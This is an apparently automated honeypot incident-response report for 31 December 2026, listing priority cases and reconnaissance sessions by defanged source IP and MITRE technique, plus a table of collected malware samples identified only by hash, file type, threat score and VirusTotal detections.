| IR-e8e96906e923 | HIGH | `43.161.225[.]52` | 2026-12-31 05:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-051557ffe6ab | HIGH | `95.58.255[.]251` | 2026-12-31 05:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-019e5169638e | HIGH | `8.222.154[.]102` | 2026-12-31 05:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ff54630b0da2 | HIGH | `35.210.192[.]98` | 2026-12-31 05:24 | Y | 2 | 0 | `T1078` |
| IR-fb34003513d6 | HIGH | `35.210.192[.]98` | 2026-12-31 05:24 | Y | 1 | 0 | `T1078` |
| IR-1c2bae98c49f | HIGH | `35.210.192[.]98` | 2026-12-31 05:24 | Y | 2 | 0 | `T1078` |
| IR-b964f79b8b01 | HIGH | `35.210.192[.]98` | 2026-12-31 05:24 | Y | 0 | 0 | `T1078` |
| IR-015034ed6754 | HIGH | `35.210.192[.]98` | 2026-12-31 05:24 | Y | 13 | 0 | `T1078` |
| IR-d4fbc19b012e | HIGH | `138.226.239[.]233` | 2026-12-31 05:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5c65b3a9a24b | HIGH | `138.226.239[.]234` | 2026-12-31 05:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5c1327ffbafa | HIGH | `121.147.201[.]82` | 2026-12-31 05:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-96ef6cfa13d0 | HIGH | `94.125.103[.]132` | 2026-12-31 05:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6995a6e04258 | HIGH | `88.205.172[.]170` | 2026-12-31 05:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-187462fd0e77 | HIGH | `35.210.228[.]188` | 2026-12-31 05:39 | Y | 2 | 0 | `T1078` |
| IR-bf5946834f6c | HIGH | `47.236.43[.]225` | 2026-12-31 05:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c1aafe073785 | HIGH | `77.239.124[.]242` | 2026-12-31 06:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-3ea9659faf3d | HIGH | `35.210.228[.]207` | 2026-12-31 06:00 | Y | 2 | 0 | `T1078` |
| IR-4a1954e0783a | HIGH | `8.222.130[.]144` | 2026-12-31 06:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-10aa5ba94394 | HIGH | `80.94.92[.]234` | 2026-12-31 06:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f4eaf99a901c | HIGH | `47.93.40[.]73` | 2026-12-31 06:03 | Y | 6 | 0 | `T1059.004 · T1078 · T1105` |
| IR-c84432f48af2 | HIGH | `80.94.92[.]234` | 2026-12-31 06:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-dc6cc9858925 | HIGH | `80.94.92[.]234` | 2026-12-31 06:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-60263b00c65c | HIGH | `80.94.92[.]234` | 2026-12-31 06:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5391dc7b8876 | HIGH | `80.94.92[.]234` | 2026-12-31 06:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-840bd4c150fe | HIGH | `47.245.59[.]81` | 2026-12-31 06:13 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6e1fe914b03b | HIGH | `142.93.218[.]158` | 2026-12-31 06:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d0cf203e71aa | HIGH | `80.94.92[.]234` | 2026-12-31 06:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5c68c9dd60f6 | HIGH | `189.165.9[.]205` | 2026-12-31 06:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b71fe0abd6f3 | HIGH | `80.94.92[.]234` | 2026-12-31 06:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e6f5f312d084 | HIGH | `80.94.92[.]234` | 2026-12-31 06:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-65121cb77fab | HIGH | `80.94.92[.]234` | 2026-12-31 06:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7b183fe24b57 | HIGH | `80.94.92[.]234` | 2026-12-31 06:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2cb6c18c75c3 | HIGH | `172.236.127[.]133` | 2026-12-31 06:25 | Y | 3 | 0 | `T1078` |
_… 207 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **3** | 2026-12-31 10:58 | 2026-12-31 14:20 | 3m | 0 | `T1592` | 🟢 LOW |
| `31.220.0[.]26` | **2** | 2026-12-31 09:44 | 2026-12-31 10:45 | 0m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]210` | **2** | 2026-12-31 15:52 | 2026-12-31 17:20 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `80.94.92[.]234` | **2** | 2026-12-31 05:58 | 2026-12-31 06:14 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `101.96.214[.]98` | 1 | 2026-12-31 12:08 | 2026-12-31 12:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.143.239[.]254` | 1 | 2026-12-31 17:31 | 2026-12-31 17:31 | 37s | 0 | `T1592` | 🟢 LOW |
| `109.205.211[.]122` | 1 | 2026-12-31 14:14 | 2026-12-31 14:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `113.64.234[.]82` | 1 | 2026-12-31 15:32 | 2026-12-31 15:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `134.122.86[.]209` | 1 | 2026-12-31 02:56 | 2026-12-31 02:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `134.209.191[.]201` | 1 | 2026-12-31 10:35 | 2026-12-31 10:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `138.219.194[.]206` | 1 | 2026-12-31 17:33 | 2026-12-31 17:35 | 120s | 0 | `T1592` | 🟢 LOW |
| `14.43.215[.]175` | 1 | 2026-12-31 18:39 | 2026-12-31 18:39 | 25s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]135` | 1 | 2026-12-31 17:19 | 2026-12-31 17:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]14` | 1 | 2026-12-31 17:23 | 2026-12-31 17:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]86` | 1 | 2026-12-31 17:47 | 2026-12-31 17:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `152.32.180[.]86` | 1 | 2026-12-31 03:26 | 2026-12-31 03:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `152.89.168[.]220` | 1 | 2026-12-31 05:18 | 2026-12-31 05:19 | 30s | 0 | `T1592` | 🟢 LOW |
| `157.230.31[.]138` | 1 | 2026-12-31 05:36 | 2026-12-31 05:37 | 20s | 0 | `T1592` | 🟢 LOW |
| `161.35.25[.]47` | 1 | 2026-12-31 02:56 | 2026-12-31 02:56 | 20s | 0 | `T1592` | 🟢 LOW |
| `165.245.220[.]254` | 1 | 2026-12-31 05:36 | 2026-12-31 05:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.104.11[.]51` | 1 | 2026-12-31 06:50 | 2026-12-31 06:50 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.172.161[.]242` | 1 | 2026-12-31 04:16 | 2026-12-31 04:16 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.203.217[.]60` | 1 | 2026-12-31 12:24 | 2026-12-31 12:24 | 9s | 0 | `T1592` | 🟢 LOW |
| `172.236.127[.]133` | 1 | 2026-12-31 06:25 | 2026-12-31 06:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]245` | 1 | 2026-12-31 12:47 | 2026-12-31 12:47 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]86` | 1 | 2026-12-31 08:45 | 2026-12-31 08:45 | 1s | 0 | `T1592` | 🟢 LOW |
| `173.255.212[.]137` | 1 | 2026-12-31 05:46 | 2026-12-31 05:46 | 4s | 0 | `T1592` | 🟢 LOW |
| `173.255.221[.]189` | 1 | 2026-12-31 07:40 | 2026-12-31 07:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `18.116.101[.]220` | 1 | 2026-12-31 17:48 | 2026-12-31 17:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `180.103.119[.]98` | 1 | 2026-12-31 16:23 | 2026-12-31 16:25 | 120s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]37` | 1 | 2026-12-31 12:13 | 2026-12-31 12:13 | 4s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]38` | 1 | 2026-12-31 12:13 | 2026-12-31 12:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]39` | 1 | 2026-12-31 12:13 | 2026-12-31 12:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.226.197[.]40` | 1 | 2026-12-31 12:13 | 2026-12-31 12:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.242.226[.]17` | 1 | 2026-12-31 15:46 | 2026-12-31 15:46 | 10s | 0 | `T1592` | 🟢 LOW |
| `185.41.177[.]58` | 1 | 2026-12-31 17:07 | 2026-12-31 17:07 | 33s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-31 08:11 | 2026-12-31 08:13 | 120s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-31 17:33 | 2026-12-31 17:35 | 120s | 0 | `T1592` | 🟢 LOW |
| `189.165.9[.]205` | 1 | 2026-12-31 06:18 | 2026-12-31 06:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `190.142.132[.]138` | 1 | 2026-12-31 18:27 | 2026-12-31 18:29 | 120s | 0 | `T1592` | 🟢 LOW |
| `191.97.217[.]192` | 1 | 2026-12-31 07:55 | 2026-12-31 07:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `192.155.88[.]231` | 1 | 2026-12-31 12:47 | 2026-12-31 12:47 | 4s | 0 | `T1592` | 🟢 LOW |
| `194.67.95[.]194` | 1 | 2026-12-31 14:12 | 2026-12-31 14:14 | 120s | 0 | `T1592` | 🟢 LOW |
| `197.254.60[.]58` | 1 | 2026-12-31 03:39 | 2026-12-31 03:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `198.74.56[.]135` | 1 | 2026-12-31 07:43 | 2026-12-31 07:43 | 1s | 0 | `T1592` | 🟢 LOW |
| `198.74.56[.]46` | 1 | 2026-12-31 13:38 | 2026-12-31 13:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.194.27[.]227` | 1 | 2026-12-31 05:32 | 2026-12-31 05:32 | 8s | 0 | `T1592` | 🟢 LOW |
| `213.177.179[.]80` | 1 | 2026-12-31 13:57 | 2026-12-31 13:57 | 10s | 0 | `T1592` | 🟢 LOW |
| `221.164.139[.]123` | 1 | 2026-12-31 10:58 | 2026-12-31 10:59 | 14s | 0 | `T1592` | 🟢 LOW |
| `222.187.100[.]82` | 1 | 2026-12-31 06:49 | 2026-12-31 06:49 | 6s | 0 | `T1592` | 🟢 LOW |
| `24.99.243[.]172` | 1 | 2026-12-31 09:04 | 2026-12-31 09:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.129.187[.]38` | 1 | 2026-12-31 04:13 | 2026-12-31 04:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `31.220.0[.]26` | 1 | 2026-12-31 14:45 | 2026-12-31 14:46 | 47s | 0 | `T1592` | 🟢 LOW |
| `35.206.164[.]87` | 1 | 2026-12-31 04:26 | 2026-12-31 04:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.184[.]152` | 1 | 2026-12-31 03:30 | 2026-12-31 03:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.178[.]114` | 1 | 2026-12-31 03:07 | 2026-12-31 03:07 | 6s | 0 | `T1592` | 🟢 LOW |
| `35.210.192[.]98` | 1 | 2026-12-31 05:24 | 2026-12-31 05:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.228[.]188` | 1 | 2026-12-31 05:38 | 2026-12-31 05:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.228[.]207` | 1 | 2026-12-31 05:59 | 2026-12-31 05:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.93[.]174` | 1 | 2026-12-31 03:51 | 2026-12-31 03:51 | 2s | 0 | `T1592` | 🟢 LOW |
| `45.168.239[.]86` | 1 | 2026-12-31 16:04 | 2026-12-31 16:04 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.186.106[.]237` | 1 | 2026-12-31 08:52 | 2026-12-31 08:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.20.186[.]151` | 1 | 2026-12-31 15:54 | 2026-12-31 15:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.14[.]197` | 1 | 2026-12-31 06:44 | 2026-12-31 06:44 | 1s | 0 | `T1592` | 🟢 LOW |
| `45.33.14[.]5` | 1 | 2026-12-31 08:45 | 2026-12-31 08:45 | 7s | 0 | `T1592` | 🟢 LOW |
| `45.33.87[.]154` | 1 | 2026-12-31 06:49 | 2026-12-31 06:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.56.79[.]53` | 1 | 2026-12-31 07:44 | 2026-12-31 07:44 | 2s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]117` | 1 | 2026-12-31 05:43 | 2026-12-31 05:43 | 6s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]134` | 1 | 2026-12-31 03:50 | 2026-12-31 03:50 | 4s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]134` | 1 | 2026-12-31 09:35 | 2026-12-31 09:36 | 4s | 0 | `T1592` | 🟢 LOW |
| `45.79.163[.]53` | 1 | 2026-12-31 14:37 | 2026-12-31 14:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]129` | 1 | 2026-12-31 13:39 | 2026-12-31 13:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]252` | 1 | 2026-12-31 14:38 | 2026-12-31 14:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.211[.]97` | 1 | 2026-12-31 04:42 | 2026-12-31 04:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.211[.]97` | 1 | 2026-12-31 15:35 | 2026-12-31 15:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `46.4.112[.]102` | 1 | 2026-12-31 05:06 | 2026-12-31 05:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `5.180.100[.]254` | 1 | 2026-12-31 12:37 | 2026-12-31 12:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `54.165.32[.]205` | 1 | 2026-12-31 07:29 | 2026-12-31 07:29 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]227` | 1 | 2026-12-31 08:15 | 2026-12-31 08:15 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.89.160[.]135` | 1 | 2026-12-31 03:39 | 2026-12-31 03:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `65.49.1[.]142` | 1 | 2026-12-31 11:58 | 2026-12-31 11:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `65.49.20[.]67` | 1 | 2026-12-31 09:24 | 2026-12-31 09:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]78` | 1 | 2026-12-31 16:03 | 2026-12-31 16:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]206` | 1 | 2026-12-31 13:26 | 2026-12-31 13:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]162` | 1 | 2026-12-31 03:45 | 2026-12-31 03:45 | 5s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]181` | 1 | 2026-12-31 16:45 | 2026-12-31 16:45 | 2s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]192` | 1 | 2026-12-31 16:42 | 2026-12-31 16:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]112` | 1 | 2026-12-31 16:13 | 2026-12-31 16:13 | 13s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]124` | 1 | 2026-12-31 03:04 | 2026-12-31 03:04 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]222` | 1 | 2026-12-31 11:04 | 2026-12-31 11:04 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]47` | 1 | 2026-12-31 13:32 | 2026-12-31 13:32 | 1s | 0 | `T1592` | 🟢 LOW |
| `69.164.217[.]245` | 1 | 2026-12-31 03:52 | 2026-12-31 03:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.193.177[.]185` | 1 | 2026-12-31 14:02 | 2026-12-31 14:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.6.142[.]213` | 1 | 2026-12-31 03:06 | 2026-12-31 03:06 | 10s | 0 | `T1592` | 🟢 LOW |
| `71.6.167[.]142` | 1 | 2026-12-31 12:30 | 2026-12-31 12:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `72.14.178[.]148` | 1 | 2026-12-31 08:45 | 2026-12-31 08:45 | 3s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]17` | 1 | 2026-12-31 10:02 | 2026-12-31 10:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]17` | 1 | 2026-12-31 13:27 | 2026-12-31 13:27 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]238` | 1 | 2026-12-31 08:27 | 2026-12-31 08:27 | 8s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]242` | 1 | 2026-12-31 04:20 | 2026-12-31 04:21 | 8s | 0 | `T1592` | 🟢 LOW |
| `78.163.191[.]123` | 1 | 2026-12-31 10:24 | 2026-12-31 10:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.11.169[.]240` | 1 | 2026-12-31 17:35 | 2026-12-31 17:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `80.73.14[.]17` | 1 | 2026-12-31 10:09 | 2026-12-31 10:10 | 16s | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]179` | 1 | 2026-12-31 15:32 | 2026-12-31 15:33 | 9s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `81.129.158[.]142` | 1 | 2026-12-31 05:06 | 2026-12-31 05:06 | 14s | 0 | `T1592` | 🟢 LOW |
| `85.11.167[.]169` | 1 | 2026-12-31 14:39 | 2026-12-31 14:40 | 1s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-31 03:03 | 2026-12-31 03:03 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-31 13:27 | 2026-12-31 13:28 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.206.237[.]97` | 1 | 2026-12-31 18:19 | 2026-12-31 18:19 | 12s | 0 | `T1592` | 🟢 LOW |
| `85.217.140[.]12` | 1 | 2026-12-31 08:24 | 2026-12-31 08:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]67` | 1 | 2026-12-31 10:29 | 2026-12-31 10:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.44.145[.]73` | 1 | 2026-12-31 08:53 | 2026-12-31 08:55 | 120s | 0 | `T1592` | 🟢 LOW |
| `86.100.102[.]132` | 1 | 2026-12-31 08:04 | 2026-12-31 08:04 | 14s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]11` | 1 | 2026-12-31 17:51 | 2026-12-31 17:53 | 120s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]77` | 1 | 2026-12-31 03:17 | 2026-12-31 03:17 | 3s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `93.123.109[.]204` | 1 | 2026-12-31 08:25 | 2026-12-31 08:26 | 3s | 0 | `T1592` | 🟢 LOW |
| `93.158.90[.]56` | 1 | 2026-12-31 17:34 | 2026-12-31 17:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `93.158.90[.]58` | 1 | 2026-12-31 17:34 | 2026-12-31 17:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `93.158.90[.]70` | 1 | 2026-12-31 17:34 | 2026-12-31 17:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `93.174.93[.]12` | 1 | 2026-12-31 17:52 | 2026-12-31 17:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `94.102.49[.]125` | 1 | 2026-12-31 04:21 | 2026-12-31 04:21 | 0s | 0 | `T1592` | 🟢 LOW |
| `94.158.58[.]96` | 1 | 2026-12-31 12:07 | 2026-12-31 12:07 | 0s | 0 | `T1592` | 🟢 LOW |
| `98.28.131[.]127` | 1 | 2026-12-31 08:08 | 2026-12-31 08:08 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `054fb71be29f959bf729d0fe5d07f0347d6b041dba7aa8782ee7b11c113d3d40` | Unknown binary | `054fb71be29f959b...` | 0/100 | 🟢 LOW | Not in VT |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db26d3d55081b65bee92331e83d7985ba46f76a3b890133d00bd2e0ab3885d5` | Unknown binary | `0db26d3d55081b65...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `17abc52377d48c1849d7ab78f73174dcf66bc11d454edbd9b0ae7e645cf9ee19` | Unknown binary | `17abc52377d48c18...` | 0/100 | 🟢 LOW | Not in VT |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
